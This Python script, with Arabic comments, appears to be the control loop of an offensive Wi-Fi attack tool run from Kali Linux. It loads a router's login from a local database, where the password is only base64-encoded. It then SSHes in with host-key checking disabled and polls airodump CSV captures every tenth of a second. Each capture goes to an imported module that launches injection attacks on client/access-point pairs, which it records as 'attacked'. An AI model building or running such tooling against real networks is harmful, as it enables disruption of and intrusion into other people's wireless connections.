#!/usr/bin/env python3
import subprocess
import os
import sys
import glob
import time

BASE_DIR = "/home/kali/534C_v2"
sys.path.append(os.path.join(BASE_DIR, 'v2_core'))
sys.path.append(os.path.join(BASE_DIR, 'v2_modules'))

import v2_trap_guardian

def get_latest_live_csv_file(target_dir):
    """[🔷 موديول الفلترة الحركي المطور]: التفتيش والتقاط أحدث ملف CSV يكتب فيه الأيردومب حالياً بالذاكرة لمنع العمى"""
    # البحث عن كافة الملفات التي تبدأ بالبادئة المخصصة للـ 2G
    search_pattern = os.path.join(target_dir, "radar_v2_2G-*.csv")
    csv_files = glob.glob(search_pattern)
    if not csv_files:
        return None
    # فرز الملفات بناءً على وقت آخر تعديل عتادي واقتناص الأحدث والأعلى ترقيماً فوراً
    return max(csv_files, key=os.path.getmtime)

def start_v2_trap(ip, user, password, alias, mode, target_radio):
    G_SOFT = "\033[38;5;150m"; R_SOFT = "\033[38;5;167m"; D_GRAY = "\033[38;5;244m"; RESET = "\033[0m"
    clean_alias = str(alias).strip().replace(" ", "_")
    
    # تأمين مسار مجلد الحفظ المخصص للجهاز
    target_dir = os.path.join(BASE_DIR, "HYB534")
    os.makedirs(target_dir, exist_ok=True)
    
    ssh_exec = f"sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o WarnWeakCrypto=no {user}@{ip}"
    
    print(G_SOFT + f"\n📡 [ محرك الرادار r2.0 - نظام الملاحقة والمقارنة الديناميكية للملفات حياً ]" + RESET)
    print(D_GRAY + f" [*] الكروت اليدوية المعتمدة بالذاكرة للحقن المزدوج: [ phy0-mon1 ]" + RESET)
    print(D_GRAY + "━"*75 + RESET)

    # استجواب القناة الحية المشتعلة بالسيرفر البعيد يدوياً الآن بالملي
    res_ch = subprocess.run(f"{ssh_exec} \"uci get wireless.{target_radio}.channel 2>/dev/null\"", shell=True, stdout=subprocess.PIPE, text=True)
    target_channel = res_ch.stdout.strip() if res_ch.stdout.strip() else "6"
    
    print(G_SOFT + f" [✔️] موديول الاستجواب يكتشف تشغيلك اليدوي للأكسس على القناة: [{target_channel}]" + RESET)
    print(G_SOFT + f" [🚀] محرك الدمج والفرز الخارق (10 تحديثات/ثانية) شغال الآن..." + RESET)
    print(R_SOFT + " 🔥 اضغط Ctrl+C يدوياً بداخل هذا التيرمنال للانسحاب وإيقاف توليد الأكواد النصية.\n" + RESET)

    attacked_pairs = set()
    attacked_bssids_general = set()
    discovered_aps = {}
    mon_attack = "phy0-mon1"
    
    try:
        while True:
            # [✔️] الفلترة الذكية الخارجية: التقاط اسم أحدث ملف ولده الأيردومب حياً الآن في هذه اللحظة رغماً عن الترقيم المكرر
            live_csv_path = get_latest_live_csv_file(target_dir)
            
            if live_csv_path and os.path.exists(live_csv_path):
                # قضم وفرز الملف المحدث وتوليد طلقات الحقن بداخل السكربت الموازن المستقل
                v2_trap_guardian.process_live_csv_and_attack(live_csv_path, target_channel, mon_attack, ssh_exec, attacked_pairs, attacked_bssids_general, discovered_aps)
            
            sys.stdout.write(f"\r\033[38;5;244m ⚙️  المصيدة r2.0 تقفل ديناميكياً على الملف: ({os.path.basename(live_csv_path) if live_csv_path else 'Waiting...'}) | الأهداف: ({len(attacked_pairs)})\033[0m")
            sys.stdout.flush()
            
            # سرعة تحديث خارقة بمعدل 0.1 ثانية لخطف وحصد المحطات والماكات العشوائية فوراً وبلا عجمة
            time.sleep(0.1)
            
    except KeyboardInterrupt:
        print(R_SOFT + f"\n[💡] تم إنهاء محرك التحليل وفرز الملفات الحية بسلام." + RESET)

if __name__ == "__main__":
    import sqlite3, base64
    db_p = "/home/kali/534C/routers_system.db"
    if not os.path.exists(db_p): print("[-] قاعدة البيانات مفقودة."); sys.exit(1)
    conn = sqlite3.connect(db_p); cur = conn.cursor()
    cur.execute("SELECT id, alias, ip, username, password FROM routers WHERE id=1"); row = cur.fetchone(); conn.close()
    
    if row:
        r_id, alias, ip, user, enc_pass = row
        password = base64.b64decode(enc_pass.encode()).decode()
        start_v2_trap(ip, user, password, alias, "2G", "radio0")
